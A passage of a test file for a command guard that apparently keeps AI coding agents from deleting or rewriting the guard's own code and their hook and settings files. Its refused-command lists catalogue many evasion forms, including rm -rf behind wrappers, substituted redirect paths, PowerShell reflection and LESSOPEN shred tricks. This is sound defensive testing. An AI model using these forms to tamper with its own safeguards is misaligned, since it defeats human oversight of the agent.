    (f) => `/usr/bin/python3 -c "__import__('os').remove('${f.replace(/"/g, '')}')"`,
    // the everyday words where they are the command
    (f) => `sudo link ${f} /tmp/g`, (f) => `/bin/link ${f} /tmp/g`, (f) => `/usr/bin/mount --bind ${f} /tmp/m`, (f) => `Get-Item x | ForEach-Object { cli ${f} }`,
  ];
  const refused = [
    ...files.flatMap((f) => forms.map((w) => w(f))),
    'node_modules/.bin/prettier --write opencode.json',
    'cd ~/.claude-board && /bin/rm -rf guard', 'cd ~/.claude-board && unlink guard/core.mjs',
  ];
  const allowed = [
    `cat ${GUARD_FILE}`, `ls -la ${GUARD_FILE}`, 'ls ~/.claude-board/bin', 'cat ~/.claude/touch', 'unlink /tmp/x', 'link a b', 'grep -rn trash src',
    'fsutil reparsepoint query ~/.claude-board/guard', `fsutil hardlink list ${GUARD_FILE}`, `fsutil file queryfileid ${GUARD_FILE}`,
    `[IO.File]::ReadAllText("${GUARD_FILE}")`, `[IO.File]::OpenRead("${GUARD_FILE}")`, `[IO.File]::Exists("${GUARD_FILE}")`,
    `python3 -c "import os; print(os.path.islink('${GUARD_FILE}'))"`, `python3 -c "print(Path('${GUARD_FILE}').is_symlink())"`, `node -e "console.log(require('fs').readlinkSync('.codex'))"`,
    '/usr/bin/cat .codex/config.toml', 'cat .codex/profile.settings',
    String.raw`grep -rn "\.claude-board" cli`, 'grep -n link .claude/settings.json', 'grep -n mount .codex/config.toml', 'ls .codex cli',
  ];
  for (const role of ALL_ROLES) assert.deepEqual(wrongRows(refused, allowed)(role), [], role);
});

test('a redirect into a fenced path is judged by its whole target, spaces and substitutions included', () => {
  const refused = [
    'echo x > "$(printenv HOME)/.claude-board/guard/core.mjs"', 'echo x >> "$(printenv HOME)/.claude-board/guard/core.mjs"', 'echo x > $(printenv HOME)/.claude-board/x',
    'echo x > "$(echo $HOME)"/.claude-board/x', 'echo x >`printenv HOME`/.claude-board/x', 'echo x > "$HOME/a b/../.claude-board/x"', "echo x > '/home/a b/.codex/hooks.json'",
    'echo x > "$(dirname "$HOME")/u/.claude-board/x"', 'echo x > $(cygpath -u "$USERPROFILE")/.claude-board/x', 'echo x 2> "/home/a b/.claude/settings.json"', 'echo x->"$(printenv HOME)/.claude-board/x"',
  ];
  const allowed = [
    'echo x > "/tmp/a b/c.txt"', 'echo x > "$(pwd)/out.txt"', 'echo "=>" ".claude-board"', 'cat "$(printenv HOME)/.claude-board/x"', 'cat "/home/a b/.codex/hooks.json" > /tmp/copy.txt',
    'echo ".codex is the folder" > "/tmp/a b.md"',
  ];
  for (const role of ALL_ROLES) assert.deepEqual(wrongRows(refused, allowed)(role), [], role);
});

// #5085: a writer or remover behind any folder is still that program. Only a segment that plainly reads may name such a
// path as data
test('a writer named behind any folder or a backslash is judged, and a plain read of such a path passes', () => {
  const targets = ['~/.claude-board', GUARD_FILE, '.codex/hooks.json'];
  const forms: ((f: string) => string)[] = [
    (f) => `/bin/rm -rf ${f}`, (f) => String.raw`\rm -rf ${f}`, (f) => `find ${f} -exec /bin/rm -f {} +`, (f) => `find build -exec /opt/x/rm ${f} +`,
    (f) => `./rm -rf ${f}`, (f) => `~/tools/rm ${f}`, (f) => `/usr/local/Cellar/coreutils/9/libexec/gnubin/rm ${f}`, (f) => String.raw`C:\tools\rm.exe ${f}`,
    (f) => String.raw`& "C:\x y\tools\rm.exe" ${f}`, (f) => `sudo /opt/x/rm ${f}`, (f) => `nice /opt/x/mv ${f} /tmp/x`, (f) => `echo y | xargs /opt/x/unlink ${f}`,
    (f) => `bash -c "/opt/x/rm ${f}"`, (f) => `/opt/x/cp x ${f}`, (f) => `./ln -s ${f} /tmp/l`, (f) => `~/tools/link ${f} /tmp/l`,
    // a reading command that runs something else is not a plain read
    (f) => `ls $(/opt/x/rm ${f})`, (f) => `cat <(/opt/x/rm ${f})`, (f) => `cat x; /opt/x/rm ${f}`, (f) => `grep x \`/opt/x/rm ${f}\``, (f) => `X=1 /opt/x/rm ${f}`,
    (f) => `rg --pre /opt/x/rm x ${f}`,
  ];
  const allowed = [
    'cat ~/.claude/touch', 'cat ~/.claude-board/x/move', 'ls -la ~/.claude-board/bin/rm', 'grep -rn x ~/.claude-board/tools/install', 'head -5 .pi/tools/copy',
    String.raw`Get-Content .pi\scripts\copy`, String.raw`type .pi\x\del`, '(cat docs/code .codex/config.toml)', 'stat .pi/x/patch', 'wc -l ~/.claude-board/x/mv', 'Test-Path ~/.claude-board/bin/ln',
    String.raw`cd C:\work\move && cat .codex/config.toml`,
  ];
  for (const role of ALL_ROLES) assert.deepEqual(wrongRows(targets.flatMap((f) => forms.map((w) => w(f))), allowed)(role), [], role);
});

// #5087: the other cmdlets and programs that write a file
test('every other writer is judged on a fenced path', () => {
  const targets = [GUARD_FILE, '.codex/hooks.json', 'opencode.json'];
  const forms: ((f: string) => string)[] = [
    (f) => `Tee-Object -FilePath ${f}`, (f) => `Get-Date | tee-object ${f}`, (f) => `irm https://example.com/x -OutFile ${f}`, (f) => `Invoke-RestMethod https://example.com/x -outf:${f}`,
    (f) => `Invoke-Sqlcmd -Query x -OutputFile ${f}`, (f) => `Export-Csv -Path ${f}`, (f) => `Get-Date | Export-Clixml ${f}`, (f) => `Get-Date | epcsv ${f}`, (f) => `Start-Transcript -Path ${f}`,
    (f) => `Set-Item ${f} x`, (f) => `si ${f} x`, (f) => `Set-ItemProperty ${f} IsReadOnly $false`, (f) => `sp ${f} IsReadOnly $false`, (f) => `New-ItemProperty ${f} -Name a`,
    (f) => `Remove-ItemProperty ${f} -Name a`, (f) => `rp ${f} a`, (f) => `Set-Acl ${f} $a`, (f) => `Compress-Archive x ${f}`,
    (f) => `sort -o ${f} x`, (f) => `sort -uo ${f} x`, (f) => `sort x --output=${f}`, (f) => `sort x /o ${f}`, (f) => `/usr/bin/sort -o ${f} x`, (f) => `gsort -o ${f} x`,
    (f) => `split x ${f}`, (f) => `sudo split x ${f}`, (f) => `ditto /tmp/x ${f}`, (f) => `scp h:/x ${f}`, (f) => `cpio -p ${f}`, (f) => `gio remove ${f}`, (f) => `gio copy x ${f}`,
  ];
  const allowed = [
    `sort ${GUARD_FILE}`, 'sort -k2 -u .codex/hooks.json', 'sort --check .codex/hooks.json', 'cat opencode.json | sort', 'grep -n split .claude/settings.json', 'grep -n si .codex/config.toml',
    'grep -n sp .codex/config.toml', 'grep -n "export " .codex/config.toml', 'grep -n outfile .codex/config.toml', `gio info ${GUARD_FILE}`, `gio cat ${GUARD_FILE}`,
    `Get-ItemProperty ${GUARD_FILE}`, `Get-Acl ${GUARD_FILE}`,
  ];
  for (const role of ALL_ROLES) assert.deepEqual(wrongRows(targets.flatMap((f) => forms.map((w) => w(f))), allowed)(role), [], role);
});

// PR 300 review: wrappers before an everyday word, brackets after a reading program, indirect .NET names, sort's
// shortened output options
test('an everyday word behind a program that runs it, brackets after a reader, indirect .NET calls and sort prefixes are judged', () => {
  const targets = [GUARD_FILE, '.codex/hooks.json'];
  const tick = '\x60';
  const forms: ((f: string) => string)[] = [
    (f) => `env link ${f} /tmp/g`, (f) => `command link ${f} /tmp/g`, (f) => `exec link ${f} /tmp/g`, (f) => `nohup link ${f} /tmp/g`, (f) => `nice -n 5 link ${f} /tmp/g`,
    (f) => `time link ${f} /tmp/g`, (f) => `X=1 link ${f} /tmp/g`, (f) => `A="x y" B=2 link ${f} /tmp/g`, (f) => `echo y | xargs link ${f}`, (f) => `/usr/bin/env link ${f} /tmp/g`,
    (f) => `timeout 5 mount x ${f}`, (f) => `sudo -u root link ${f} /tmp/g`, (f) => `env -i split x ${f}`, (f) => `X=$(date) link ${f} /tmp/g`, (f) => `if true; then link ${f} /tmp/g; fi`,
    (f) => `find build -exec link ${f} {} +`, (f) => `bash -c "link ${f} /tmp/g"`, (f) => `cmd /c link ${f} x`, (f) => `iex "link ${f} /tmp/g"`, (f) => `2>/dev/null link ${f} /tmp/g`,
    (f) => `$null = si ${f} x`, (f) => `"link" ${f} /tmp/g`, (f) => `echo "$(link ${f} /tmp/g)"`, (f) => `! link ${f} /tmp/g`,
    (f) => `$x.y::Delete('${f}')`, (f) => `[IO.File] ::Delete('${f}')`,
    // a quoted separator does not make what follows the string a read
    (f) => `grep -E "a|b" x (/bin/rm ${f})`, (f) => `cat "a;" ; /bin/rm ${f}`, (f) => `echo "a|grep unlink" ; unlink ${f}`, (f) => `echo "a|cat b" | tee-object ${f}`,
    (f) => `x \\; cat /bin/rm ${f}`, (f) => `less +!link ${f} /tmp/g`,
    // a bracket or brace runs a command inside a reading one (PowerShell), and rg and less run programs themselves
    (f) => `cat (/bin/rm -rf ${f})`, (f) => `ls @(/bin/rm -rf ${f})`, (f) => String.raw`Get-Content (C:\PROGRA~1\Git\usr\bin\rm.exe -rf ${f})`, (f) => `cat x { /bin/rm ${f} }`,
    (f) => `grep x (unlink ${f})`, (f) => `less +!/bin/rm ${f}`, (f) => `rg --pre=/opt/x/rm x ${f}`, (f) => `rg "--pre" /opt/x/rm x ${f}`, (f) => `rg --hostname-bin /opt/x/rm x ${f}`,
    (f) => `GIT_EXTERNAL_DIFF=/bin/rm git diff ${f}`, (f) => `cat x | /bin/rm ${f}`, (f) => `grep x y; unlink ${f}`, (f) => `grep -n x <(unlink ${f})`,
    // a segment that starts inside a quoted string only looks like a read
    (f) => `echo "x; cat " (/bin/rm -rf ${f}) "`, (f) => `echo 'x; cat ' (/bin/rm -rf ${f}) '`, (f) => `echo "x; cat " (/bin/rm -rf ${f})`,
    (f) => `echo "a\\"; cat " (/bin/rm -rf ${f}) "`, (f) => `x # "\necho "x; cat " (/bin/rm -rf ${f}) "`, (f) => `echo ${tick}"; echo "x; cat " (/bin/rm -rf ${f}) "`,
    (f) => `x <# " #>; echo "x; cat " (/bin/rm -rf ${f}) "`, (f) => `echo ”x; cat ” (/bin/rm -rf ${f})`,
    (f) => `$x#"\necho "x; cat " (/bin/rm -rf ${f}) "`, (f) => `less -N+!/bin/rm ${f}`, (f) => `cat x\r/bin/rm -rf ${f}`,
    // .NET: a member in quotes or computed, a type held in a variable or built in brackets
    (f) => `[IO.File]::'Delete'('${f}')`, (f) => `[IO.Directory]::"Delete"('${f}')`, (f) => `$t=[IO.File]; $t::Delete('${f}')`, (f) => `('System.IO.File' -as [type])::Delete('${f}')`,
    (f) => `$t::'Delete'('${f}')`, (f) => `$` + `{t}::Delete('${f}')`, (f) => `[IO.File]::$m('${f}')`, (f) => `[IO.File]::('Delete')('${f}')`, (f) => `(Get-Item '${f}').'Delete'()`,
    (f) => `[IO.File]::Open('${f}', 'Open', 'Write')`, (f) => `[IO.File]::Open('${f}', 'Create', 'Read')`, (f) => `[IO.File]::Open('${f}', 'Open', 'Read'); [IO.File]::Delete('${f}')`,
    (f) => `[IO.File]::Open('${f}', 'Open', 'Read').Dispose()`,
    // sort's output option shortened (GNU takes a prefix, Windows documents /O[UTPUT]) or quoted
    (f) => `sort --out=${f} x`, (f) => `sort --o=${f} x`, (f) => `sort --outp ${f} x`, (f) => `sort x /OUTPUT ${f}`, (f) => `sort x /outp ${f}`, (f) => `sort "--output=${f}" x`, (f) => `sort "-o" ${f} x`,
  ];
  for (const role of ALL_ROLES) assert.deepEqual(wrongRows(targets.flatMap((f) => forms.map((w) => w(f))), [])(role), [], role);
});

// PR 300 re-review: pwsh takes blanks around :: and inside the type's brackets and finds a method by reflection; less
// (macOS more too) runs programs from its own options; git grep -O runs one; a lone CR ends a pwsh line
test('spaced and reflected .NET names, less and git grep -O, and a lone CR are judged', () => {
  const targets = [GUARD_FILE, '.codex/hooks.json'];
  const forms: ((f: string) => string)[] = [
    (f) => `[IO.File]:: Delete('${f}')`, (f) => `[IO.File]::\tDelete('${f}')`, (f) => `[ IO.File ]::Delete('${f}')`, (f) => `[IO.File ]::Delete('${f}')`, (f) => `[ System.IO.File ] ::  Delete('${f}')`,
    (f) => `[IO.File].GetMethod('Delete').Invoke($null,@('${f}'))`, (f) => `[IO.File].InvokeMember('Delete','InvokeMethod',$null,$null,@('${f}'))`, (f) => `[IO.File]. GetMethods()[0].Invoke($null, @('${f}'))`,
    (f) => `[IO.File].'GetMember'('Delete')[0].Invoke($null,@('${f}'))`, (f) => `[IO.File].GetTypeInfo().GetDeclaredMethod('Delete').Invoke($null,@('${f}'))`,
    // line ends and comments around the member's name, an assembly name after the type's (parsed, never run)
    (f) => `[IO.File]::\nDelete('${f}')`, (f) => `[IO.File]::\r\n\n  Delete('${f}')`, (f) => `[IO.File]::\rDelete('${f}')`, (f) => `[IO.File]<# c #>::Delete('${f}')`, (f) => `[IO.File]::<# c\nd #>Delete('${f}')`,
    (f) => `[IO.File]:: #c\nDelete('${f}')`, (f) => `[IO.File]::#c\n# d\nDelete('${f}')`, (f) => `echo '::#'; [IO.File]::\nDelete('${f}')`, (f) => `[IO.File].\nGetMethod('Delete').Invoke($null,@('${f}'))`,
    (f) => `[System.IO.File, mscorlib]::Delete('${f}')`, (f) => `[IO.File,System.Private.CoreLib, Version=4.0.0.0]:: Delete('${f}')`,
    (f) => `less '--lesskey-content=#env\\nLESSOPEN=|shred -u %s' ${f}`, (f) => `more '--lesskey-content=#env\\nLESSOPEN=|shred -u %s' ${f}`,
    (f) => `git grep -O'gtee' x -- ${f}`, (f) => `git grep -nOunlink x -- ${f}`, (f) => `git grep --open-files-in-pager=unlink x -- ${f}`,
    (f) => `Get-Date\rsp ${f} IsReadOnly $true`, (f) => `Get-Date\rsi ${f} x`, (f) => `Get-Date\rlink ${f} x`, (f) => `Get-Date \r mount x ${f}`,
  ];
  for (const role of ALL_ROLES) assert.deepEqual(wrongRows(targets.flatMap((f) => forms.map((w) => w(f))), [])(role), [], role);
});

// PR 300 delta review: blanks and comments after a member's dot, and what a FileInfo or DirectoryInfo writes with
test('a member after blanks or a comment, and the FileInfo and DirectoryInfo writers, are judged', () => {
  const targets = [GUARD_FILE, '.claude/settings.json', '.git/config'];
  const forms: ((f: string) => string)[] = [
    (f) => `(Get-Item ${f}).<# c #>Delete()`, (f) => `(gi ${f}).\tDelete()`, (f) => `[IO.FileInfo]::new('${f}'). Delete()`, (f) => `(gi ${f}). MoveTo('x')`,
    (f) => `(gi ${f}).  CopyTo('y')`, (f) => `(gi ${f}). <# c #> \n Delete()`, (f) => `(gi ${f}).<# c\nd #>Delete()`, (f) => `(gi ${f}) | % { $_. Delete() }; (gi ${f}). 'Delete'()`,
    (f) => `[IO.FileInfo]::new('${f}').CreateText()`, (f) => `[IO.FileInfo]::new('${f}').Create()`, (f) => `[IO.FileInfo]::new('${f}').Create( )`,
    (f) => `[IO.FileInfo]::new('${f}').Open('Create')`, (f) => `(gi ${f}).Open([IO.FileMode]::Truncate)`, (f) => `(gi ${f}).Open('Open','Write')`,
    (f) => `(gi ${f}).Open('Open', [IO.FileAccess]::ReadWrite)`, (f) => `(gi ${f}).Open(2)`, (f) => `(gi ${f}).Open($m)`, (f) => `(gi ${f}).'Open'('Append')`,
    (f) => `[IO.FileInfo]::new('${f}').OpenWrite()`, (f) => `(gi ${f}). AppendText()`, (f) => `(gi ${f}).Encrypt()`, (f) => `(gi ${f}).Decrypt()`,
    (f) => `[IO.DirectoryInfo]::new('${f}').CreateSubdirectory('x')`, (f) => `(gi ${f}).SetAccessControl($a)`,
    (f) => `(gi ${f}).IsReadOnly = $true`, (f) => `(gi ${f}).IsReadOnly=$false`, (f) => `(gi ${f}). 'IsReadOnly' = $true`, (f) => `(gi ${f}).<# c #>Attributes = 'Hidden'`,
    (f) => `(gi ${f}).LastWriteTime = Get-Date`, (f) => `(gi ${f}).CreationTimeUtc = $d`,
    // Open with the mode alone gives write access too
    (f) => `(gi ${f}).Open('Open').SetLength(0)`, (f) => `(gi ${f}).Open([IO.FileMode]::Open).SetLength(0)`,
    // the name in brackets, and a comment before the dot
    (f) => `(gi ${f}).('Delete')()`, (f) => `(gi ${f}). ( "MoveTo" ) ('x')`, (f) => `(gi ${f})<# c #>.OpenWrite()`,
  ];
  const reads: ((f: string) => string)[] = [
    (f) => `(gi ${f}).IsReadOnly`, (f) => `(gi ${f}).IsReadOnly -eq $true`, (f) => `(gi ${f}).Attributes`, (f) => `(gi ${f}).LastWriteTime`, (f) => `(gi ${f}).OpenRead()`,
    (f) => `(gi ${f}).OpenText().ReadToEnd()`, (f) => `(gi ${f}).Open('Open','Read')`, (f) => `(gi ${f}). Length`, (f) => `(Get-Item ${f}).<# c #>FullName`,
    (f) => `node -e "const o = Object.create(null); require('fs').readFileSync('${f}')"`, (f) => `python3 -c "print(Path('${f}').open().read())"`,
  ];
  for (const role of ALL_ROLES) assert.deepEqual(wrongRows(targets.flatMap((f) => forms.map((w) => w(f))), targets.flatMap((f) => reads.map((w) => w(f))))(role), [], role);
});

// PR 300 second delta review: a file object writes through any member, however the member is named, so in a command
// that takes one for a protected file a writer member's name counts wherever it is a member or a string
test('a file object of a protected file writes through a member however the member is named', () => {
  const targets = [GUARD_FILE, '.claude/settings.json', '.codex/hooks.json', '.codex/config.toml', 'opencode.json', '~/.gemini/settings.json', '.agents/hooks.json', '.git/config'];
  const forms: ((f: string) => string)[] = [
    (f) => `(Get-Item ${f}).('Delete').Invoke()`, (f) => `(Get-Item ${f}).Delete.Invoke()`, (f) => `(Get-Item ${f}).'Delete'.Invoke()`, (f) => `(Get-Item ${f})."Delete".Invoke( )`,
    (f) => `(Get-Item ${f}).ForEach('Delete')`, (f) => `(Get-Item ${f}).ForEach('MoveTo','y')`, (f) => `(Get-Item ${f}).psobject.Methods['Delete'].Invoke()`, (f) => `(gi ${f}).PSObject.Methods["MoveTo"].Invoke('y')`,
    (f) => `(gi ${f}).UnixFileMode = 0`, (f) => `(gi ${f}).Replace('y',$null)`, (f) => `(gi ${f}).Replace.Invoke('y',$null)`, (f) => `(gi ${f}).CopyTo.Invoke('y')`,
    (f) => `(gi ${f}).Open.Invoke('Open')`, (f) => `(gi ${f}).('Open').Invoke(2)`, (f) => `(gi ${f}).ForEach('Open', 'Open')`, (f) => `gi ${f} | % Delete`, (f) => `gi ${f} | ForEach-Object -MemberName Delete`,
    (f) => `gci ${f} | % -m MoveTo -a 'y'`, (f) => `gi ${f} | foreach Delete`, (f) => `gi ${f} | % 'Delete'`, (f) => `gi ${f} | % { $_.Delete.Invoke() }`, (f) => `'${f}' | gi | % Delete`,
    (f) => `$m='Delete'; (gi ${f}).$m()`, (f) => `$m = "Delete"; (gi ${f}).($m)()`, (f) => `$f = gi ${f}; $f.Delete.Invoke()`, (f) => `(gci ${f}).Delete.Invoke()`, (f) => `(ls ${f}).Delete.Invoke()`,
    (f) => `(dir ${f}).MoveTo.Invoke('y')`, (f) => `(Get-ChildItem ${f}).ForEach('Delete')`, (f) => `(Microsoft.PowerShell.Management\\Get-Item ${f}).Delete.Invoke()`,
    (f) => `[IO.FileInfo]::new('${f}').Delete.Invoke()`, (f) => `([IO.FileInfo]'${f}').Delete.Invoke()`, (f) => `(New-Object IO.FileInfo '${f}').Delete.Invoke()`,
    (f) => `[IO.DirectoryInfo]::new('${f}').CreateSubdirectory.Invoke('x')`, (f) => `(gi ${f}).set_IsReadOnly($true)`, (f) => `(gi ${f}).set_Attributes('Hidden')`,
    (f) => `(gi ${f}).('IsReadOnly') = $true`, (f) => `(gi ${f}).psobject.Properties['IsReadOnly'].Value = $true`, (f) => `(gi ${f}).ForEach('IsReadOnly', $true)`,
    (f) => `(gi ${f}).SetUnixFileMode.Invoke(0)`, (f) => `(gi ${f}).psobject.Methods.Item('Delete').Invoke()`, (f) => `'${f}' |\n  gi |\n  % Delete`,
    (f) => `(gi ${f}).PSObject.Methods.Match('Delete')[0].Invoke()`, (f) => `foreach ($f in gci ${f}) { $f.Delete.Invoke() }`, (f) => `[System.IO.FileInfo[]]'${f}' | % Delete`,
    (f) => `Resolve-Path ${f} | % { (gi $_).Delete.Invoke() }`, (f) => `(& gi ${f}).Delete.Invoke()`, (f) => `(gi -LiteralPath ${f}).'MoveTo'.Invoke('y')`,
    // ForEach-Object's parameter shortened, joined with a colon, or after another one
    (f) => `gi ${f} | % -MemberName:Delete`, (f) => `gi ${f} | % -Mem Delete`, (f) => `gi ${f} | % -a 'y' MoveTo`, (f) => `gi ${f} | ForEach-Object -Verbose Delete`,
  ];
  const reads: ((f: string) => string)[] = [
    (f) => `(gi ${f}).UnixFileMode`, (f) => `(gi ${f}).Name.Replace('a','b')`, (f) => `(gi ${f}).FullName.Replace('\\','/')`, (f) => `(Get-Content ${f}).Replace('a','b')`,
    (f) => `(Get-Content ${f} -Raw) -replace 'a','b'`, (f) => `(gi ${f}).Name -replace 'a','b'`, (f) => `(gi ${f}).OpenText().ReadToEnd().Replace('a','b')`,
    (f) => `(gi ${f}).psobject.Properties['IsReadOnly'].Value`, (f) => `(gi ${f}).ForEach('FullName')`, (f) => `gi ${f} | % FullName`, (f) => `gi ${f} | Select-Object Name, LastWriteTime, Attributes`,
    (f) => `gci ${f} | % Length`, (f) => `ls ${f} | grep delete`, (f) => `ls ${f} && grep -rn "replace" src/`, (f) => `(ls ${f}).Count`, (f) => `if (Test-Path ${f}) { (gi ${f}).Length }`,
    (f) => `$a = (gi ${f}).Attributes; $a`, (f) => `$t = (gi ${f}).LastWriteTime`, (f) => `[IO.FileInfo]::new('${f}').Exists`, (f) => `(gi ${f}).CreationTime`,
    (f) => `cat ${f} | sed 's/replace/x/'`, (f) => `ls ${f}; git log --grep=delete --oneline`, (f) => `gci ${f} | foreach { $_.Name }`, (f) => `gi ${f} | % { $_.Name }`,
    (f) => `gci ${f} | ForEach-Object -MemberName FullName`, (f) => `gi ${f} | % -Process { $create }`,
  ];
  for (const role of ALL_ROLES) assert.deepEqual(wrongRows(targets.flatMap((f) => forms.map((w) => w(f))), targets.flatMap((f) => reads.map((w) => w(f))))(role), [], role);
});

test('a writer member’s name that is only a word beside a protected file passes', () => {
  const allowed = [
    `gi src | % Name; node -e "'a'.replace('a','b')" && cat opencode.json`, `cat .claude/settings.json; $s.Replace('a','b')`,
    `grep -n "'delete'" .codex/config.toml`, `ls src && echo 'delete' && cat .claude/settings.json`,
  ];
  for (const role of ALL_ROLES) assert.deepEqual(wrongRows([], allowed)(role), [], role);
});

// PR 300 third delta review: the member rule is judged over the whole command, whatever object or pipe carries the member
test('a writer member counts over the whole command that names a protected file', () => {
  const targets = [GUARD_FILE, '.claude/settings.json', '.codex/hooks.json', '.codex/config.toml', 'opencode.json', '~/.gemini/settings.json', '.agents/hooks.json', '.git/config'];
  const provider = (f: string) => `$ExecutionContext.InvokeProvider.Item.Get('${f}')[0]`;
  const forms: ((f: string) => string)[] = [
    // a line end or a comment after the member's dot
    (f) => `$f = gi ${f}; $f.\nDelete()`, (f) => `$f = gi ${f}; $f.\r\nDelete()`, (f) => `gi ${f} | % { $_.\nDelete() }`, (f) => `gi ${f} | % { $_. # c\nDelete() }`,
    (f) => `gi ${f} | % { $_. # c\r\nDelete.Invoke() }`, (f) => `$f = gi ${f}; $f. # a.b\n # c\n MoveTo('y')`, (f) => `$f = gi ${f}; $f.\n  IsReadOnly = $true`,
    // a comment that is only text inside a string hides nothing
    (f) => `echo '.# '; (gi ${f}).Delete.Invoke()`,
    // any number of pipes, and no listed source at all
    (f) => `'${f}' | Resolve-Path | Get-Item | % Delete`, (f) => `'${f}' | Convert-Path | Get-Item | ForEach-Object MoveTo y`,
    (f) => `${provider(f)}.Delete.Invoke()`, (f) => `$x = ${provider(f)}; $x.Delete()`, (f) => `${provider(f)}.IsReadOnly = $true`, (f) => `${provider(f)}.('MoveTo').Invoke('y')`,
    (f) => `${provider(f)}.ForEach('Delete')`, (f) => `${provider(f)}.psobject.Methods['Delete'].Invoke()`, (f) => `${provider(f)}.set_Attributes('Hidden')`, (f) => `cat ${f}; (gi notes.txt).Delete.Invoke()`,
    (f) => `cat ${f}; [x.y]::Item.Delete()`, (f) => `${provider(f)}.CopyTo('y')`, (f) => `$x = ${provider(f)}.Delete; $x.Invoke()`, (f) => `cat ${f}; $x.MoveTo('y')`,
    (f) => `$x = ${provider(f)}; $x.Open($m)`, (f) => `$x = ${provider(f)}; $x.Open('Open')`, (f) => `$x = ${provider(f)}; $x.Open([IO.FileMode]::Open, 'ReadWrite')`, (f) => `${provider(f)} | % Open`,
    // a path that ends like a property is no text of the object
    (f) => `(gi ${f} .codex/x.name).Replace('y',$null)`,
    // Open with a number, and any Open that is not all read-only names
    (f) => `(gi ${f}).Open('3','3')`, (f) => `(gi ${f}).Open(+2)`, (f) => `(gi ${f}).Open('2')`, (f) => `(gi ${f}).Open( 3, 3 )`, (f) => `$f = gi ${f}; $f.Open('3', '3')`,
    (f) => `$f = gi ${f}; $f.Open(+2)`, (f) => `$f = gi ${f}; $f.Open('Open')`, (f) => `$f = gi ${f}; $f.Open('OpenOrCreate')`, (f) => `$f = gi ${f}; $f.Open('Open','3')`,
    (f) => `$f = gi ${f}; $f.\nOpen(\n'2')`, (f) => `${provider(f)}.Open(3)`, (f) => `${provider(f)}.Open('Open','Write')`, (f) => `${provider(f)}.Open.Invoke(2)`,
    // Replace and Create as members of a file object
    (f) => `$f = gi ${f}; $f.Replace('y',$null)`, (f) => `$f = (gi ${f}); $f.Replace('y',$null)`, (f) => `$f = gi ${f}; $g = $f; $g.Replace('y',$null)`, (f) => `gi ${f} | % { $_.Replace('y',$null) }`,
    (f) => `(gci ${f})[0].Replace('y',$null)`, (f) => `([IO.FileInfo]'${f}').Replace('y',$null)`, (f) => `[IO.FileInfo]::new('${f}').Replace('y',$null)`, (f) => `(Get-Item -LiteralPath '${f}').Replace('y',$null)`,
    (f) => `foreach ($x in gci ${f}) { $x.Replace.Invoke('y',$null) }`, (f) => `(gi ${f}).psobject.Methods['Replace'].Invoke('y',$null)`, (f) => `(gi ${f}).ForEach('Replace','y',$null)`, (f) => `gi ${f} | % Replace y $null`,
    (f) => `$m='Replace'; (gi ${f}).$m('y',$null)`, (f) => `[IO.FileInfo]$f = '${f}'; $f.Replace.Invoke('y',$null)`, (f) => `$f = gi ${f}; $f.Directory.Create.Invoke()`, (f) => `$f = Resolve-Path ${f} | Get-Item; $f.Replace('y',$null)`,
    (f) => `(Resolve-Path ${f} | Get-Item).Replace('y',$null)`, (f) => `'${f}' | Resolve-Path | Get-Item | % Replace y $null`, (f) => `(gi ${f} | Select-Object -First 1).Replace('y',$null)`, (f) => `pwsh -c "(gi ${f}).Replace('y',$null)"`,
    (f) => `(gi 'a)b', ${f}).Replace('y',$null)`, (f) => `(gi 'a(', ${f}).Replace('y',$null)`,
    // a ToString that takes an argument may be an overriding one that returns the file object
    (f) => `$o = New-Object psobject; $o | Add-Member -Force ScriptMethod ToString { gi ${f} }; $o.ToString('o').Create()`,
    (f) => `class C { [object] ToString([string]$x) { return (gi ${f}) } }; [C]::new().ToString('o').Replace('y',$null)`,
    // other ways the object reaches a variable or a bracket, and pwsh's ?.
    (f) => `gi ${f} -OutVariable f; $f.Replace('y',$null)`, (f) => `gi ${f} -ov f; $f.Replace('y',$null)`, (f) => `Set-Variable f (gi ${f}); $f.Replace('y',$null)`, (f) => `$a, $b = (gi ${f}), 1; $a.Replace('y',$null)`,
    (f) => `(gci ${f}).Where({$_})[0].Replace('y',$null)`, (f) => `(gci ${f}).Item(0).Replace('y',$null)`, (f) => `(gi ${f})?.Replace('y',$null)`, (f) => `$f = gi ${f}; $` + `{f}?.IsReadOnly = $true`,
    // PR 300 fourth review: any receiver that is not plainly a string may be the file object, however it got there
    (f) => `gi ${f} -pv f | % { $f.Replace('y',$null) }`, (f) => `gi ${f} -PipelineVariable f | % { $f.Create() }`, (f) => `gi ${f} | % { ($_).Create() }`, (f) => `(gi ${f}).psobject.BaseObject.Replace('y',$null)`,
    (f) => `(gi ${f} | ? { $_.Length }).Replace('y',$null)`, (f) => `(gi ${f} | Where-Object { $_.Name }).Replace('y',$null)`, (f) => `$f = gi ${f}; $g = $f | select -First 1; $g.Replace('y',$null)`, (f) => `$f = gi ${f}; @($f).Replace('y',$null)`,
    (f) => `$h = @{f = gi ${f}}; $h.f.Replace('y',$null)`, (f) => `gi ${f} | & { $input.Replace('y',$null) }`, (f) => `& { $args[0].Replace('y',$null) } (gi ${f})`, (f) => `(gi ${f}).$('Create')()`,
    (f) => `$f = gi ${f}; $f.$('Replace').Invoke('y',$null)`, (f) => `(1, (gi ${f}))[1].Replace('y',$null)`, (f) => `(gi ${f}).'Directory'.Create()`, (f) => `(gi ${f}). 'Directory'.Create()`,
    (f) => `(gi ${f}).('Directory').Create()`, (f) => `$c = gci ${f}; $c.Item('x').Replace('y',$null)`, (f) => `(gi ${f}).psobject.Properties['BaseObject'].Value.Replace('y',$null)`, (f) => `$x = @{'a' = gi ${f}}; $x.'a'.Replace('y',$null)`,
    (f) => `($x = gi ${f} $y.Name).Replace('y',$null)`, (f) => `(Get-Content x | gi ${f}).Replace('y',$null)`, (f) => `$f = gi ${f}; $f."$m".Create()`, (f) => `$f = gi ${f}; $f. "Directory".Create()`,
    (f) => `[IO.File]::Open.ToString((gi ${f})).Replace('y',$null); (gi ${f}).Replace('y',$null)`, (f) => `[string]::Join(',', 'a').Length; (gi ${f}).Where('x').Replace('y',$null)`, (f) => `$c = (gi ${f}).Name; $c.Replace('a','b')`, (f) => `$t = Get-Content (gi ${f}); $t.Replace('a','b')`,
  ];
  const reads: ((f: string) => string)[] = [
    // the review's false blocks: a string's Replace or Create is no file object's
    (f) => `ls -la ${f} && node -e "console.log('a'.replace('a','b'))"`, (f) => `gi ${f}; 'a-b'.Replace('-','_')`, (f) => `(gi ${f} | % FullName).Replace('\\','/')`,
